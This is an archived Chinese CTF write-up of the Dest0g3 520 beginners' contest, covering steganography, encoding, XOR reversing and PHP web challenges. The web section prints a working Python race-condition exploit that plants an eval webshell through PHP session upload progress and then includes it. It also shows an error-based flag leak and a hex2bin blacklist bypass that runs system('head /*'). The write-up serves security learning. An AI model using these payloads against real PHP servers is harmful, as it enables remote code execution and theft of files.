---
title: Dest0g3 520迎新赛
author: shenghuo2
blog_name: shenghuo2's Blog
blog_url: https://blog.shenghuo2.top/
source_url: https://blog.shenghuo2.top/posts/143
published_at: '2022-05-26'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- Hugo
- FixIt
- Writeup
summary: misc Welcome to fxxking DestCTF关注公众号 Pngenius zsteg一把梭 binwalk分离压缩包 密码是Weak_Pas5w0rd EasyEncode压缩包 爆破密码 然后morse hex
  unicode base64套娃 cyberchef一把梭 RE simpleXOR 提...
license: 版权归原作者所有
content_hash: sha256:e2cc8de708306acc7022e18314cb83196c68af09f0ed6b4e6356d63db8ecbdc3
---

> **原文标题**：Dest0g3 520迎新赛
> **作者 / 博客**：shenghuo2（[shenghuo2's Blog](https://blog.shenghuo2.top/)）
> **原文链接**：<https://blog.shenghuo2.top/posts/143>
> **发布日期**：2022-05-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

警告

本文最后更新于 2023-01-29，文中内容可能已过时。

## misc

### Welcome to fxxking DestCTF

关注公众号

[![image-20220520142702658](./images/01.webp)](https://file.shenghuo2.top/typecho/202205201427688.png?size=large)

### Pngenius

[![image-20220520142506683](./images/02.webp)](https://file.shenghuo2.top/typecho/202205201425778.png?size=large)

zsteg一把梭

binwalk分离压缩包 密码是Weak_Pas5w0rd

### EasyEncode

压缩包 爆破密码

[![image-20220520142717623](./images/03.webp)](https://file.shenghuo2.top/typecho/202205201427669.png?size=large)

然后morse hex unicode base64套娃

cyberchef一把梭

[![image-20220520142853568](./images/04.webp)](https://file.shenghuo2.top/typecho/202205201428726.png?size=large)

## RE

### simpleXOR

[![image-20220520150925576](./images/05.webp)](https://file.shenghuo2.top/typecho/202205201509609.png?size=large)

提取出来result_0

然后异或247-i

```
result = [179,145,130,128,195,155,206,117,207,156,154,133,133,205,184,132,170,125,189,187,177,181,150,113,141,158,134,191,115,168,163,156,131,101,158,87]

for i in range(len(result)):

  print(chr(((result[i])^247)-i),end='')
```

Dest0g3{0bcgf-AdMy892-KobPW-hB6LTqG}

## WEB

### phpdest

开了半个小时开的靶机还进不去

又开了半个小时

```
<?php
highlight_file(__FILE__);
require_once 'flag.php';
if(isset($_GET['file'])) {
    require_once($_GET['file']);
}
```

wmctf2020的原题

文件上传+条件竞争 直接上脚本

```
import requests
import io
import threading

url = "http://60bc6809-4970-417b-93c2-c2f9abe7c6d7.node4.buuoj.cn:81/"
sessionID = "flag"
data = {"cmd": "system('cat flag.php');"}
def write(session):
    while True:
        f = io.BytesIO(b'a'*1024*50)
        resp = session.post(url=url,data={'PHP_SESSION_UPLOAD_PROGRESS':'<?php eval($_POST["cmd"]);?>'},files={'file':('flag.txt',f)},cookies={'PHPSESSID':sessionID})
def read(session):
    while True:
        resp = session.post(url='http://60bc6809-4970-417b-93c2-c2f9abe7c6d7.node4.buuoj.cn:81/?file=/tmp/sess_flag',data=data)
        if 'flag.txt' in resp.text:
            print(resp.text)
            event.clear()
        else:
            print("=========retry==========")
if __name__ == "__main__":
    event = threading.Event()
    with requests.session() as session:
        for i in range(1,5):
            threading.Thread(target=write, args=(session,)).start()

        for i in range(1,5):
            threading.Thread(target=read, args=(session,)).start()
    event.set()
```

### EasyPHP

```
<?php
highlight_file(__FILE__);
include "fl4g.php";
$dest0g3 = $_POST['ctf'];
$time = date("H");
$timme = date("d");
$timmme = date("i");
if(($time > "24") or ($timme > "31") or ($timmme > "60")){
    echo $fl4g;
}else{
    echo "Try harder!";
}
set_error_handler(
    function() use(&$fl4g) {
        print $fl4g;
    }
);
$fl4g .= $dest0g3;
?>
```

报错回显

post传个数组就行

```
ctf[]=1000
```

### SimpleRCE

```
<?php
highlight_file(__FILE__);
$aaa=$_POST['aaa'];
$black_list=array('^','.','`','>','<','=','"','preg','&','|','%0','popen','char','decode','html','md5','{','}','post','get','file','ascii','eval','replace','assert','exec','$','include','var','pastre','print','tail','sed','pcre','flag','scan','decode','system','func','diff','ini_','passthru','pcntl','proc_open','+','cat','tac','more','sort','log','current','\\','cut','bash','nl','wget','vi','grep');
$aaa = str_ireplace($black_list,"hacker",$aaa);
eval($aaa);
?>
```

绕过滤

hex2bin绕构造system

[![image-20220520164649376](./images/06.png)](https://file.shenghuo2.top/typecho/202205201646412.png?size=large)

发现flag在根目录

head输出

```
aaa=hex2bin('73797374656d')('head /*');
```
